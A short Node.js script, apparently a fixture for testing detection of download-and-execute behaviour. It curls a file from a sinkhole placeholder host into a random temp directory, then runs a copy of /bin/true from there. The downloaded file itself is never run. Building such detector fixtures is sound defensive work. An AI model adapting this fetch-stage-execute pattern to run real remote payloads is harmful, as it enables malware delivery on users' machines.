// Harmless: fetches from the sinkhole, then runs a copy of /bin/true from a randomly named dir.
const fs = require('fs'), os = require('os'), path = require('path');
const { execFileSync } = require('child_process');
const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dl-'));
execFileSync('curl', ['-s', '-o', path.join(dir, 'payload'), 'http://downloads.sink.example/tool']);
fs.copyFileSync('/bin/true', path.join(dir, 'tool'));
fs.chmodSync(path.join(dir, 'tool'), 0o755);
execFileSync(path.join(dir, 'tool'));
